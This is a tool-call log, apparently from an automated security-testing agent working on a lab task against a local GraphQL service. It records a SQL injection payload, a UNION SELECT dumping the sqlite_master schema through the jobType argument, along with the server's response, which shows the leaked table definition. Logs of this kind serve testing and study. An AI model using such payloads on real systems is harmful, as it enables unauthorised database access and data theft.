# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-5
- **Identifier**: union_dump_sqlite_master_fixed
- **Call ID**: 3IiaTKsvhk4OZHO7361r96ObLB7

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
body: '{"query":"{ jobs(jobType: \"normal'' UNION SELECT 1,2,(SELECT group_concat(sql,char(10)) FROM sqlite_master),4-- \") { id type } }"}'
content-type: application/json
https: auto
method: POST
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32809/graphql/
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32809/graphql/)
[info] request packet (363 bytes):
POST /graphql/ HTTP/1.1
Host: 127.0.0.1:32809
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/json
Content-Length: 131

{"query":"{ jobs(jobType: \"normal' UNION SELECT 1,2,(SELECT group_concat(sql,char(10)) FROM sqlite_master),4-- \") { id type } }"}
[info] remote 127.0.0.1:32809 is open
[info] dns: 554ns, connect: 296.93µs, server: 6.719911ms, total: 7.468097ms
[info] response: HTTP/1.1 200 OK (body size: 168)
[info] request packet [size:363] saved to /home/djx/yakit-projects/temp/http-request-3155339070.txt
[info] response packet [size:294] saved to /home/djx/yakit-projects/temp/http-response-2938876106.txt
[info] response packet (294 bytes):
HTTP/1.1 200 OK
date: Thu, 03 Dec 2026 08:04:09 GMT
server: uvicorn
content-type: application/json
Content-Length: 168

{"data": {"jobs": [{"id": 1, "type": "CREATE TABLE jobs (\n        id INTEGER PRIMARY KEY,\n        name TEXT,\n        type TEXT,\n        description TEXT\n    )"}]}}
``````````

## STDERR

(empty)
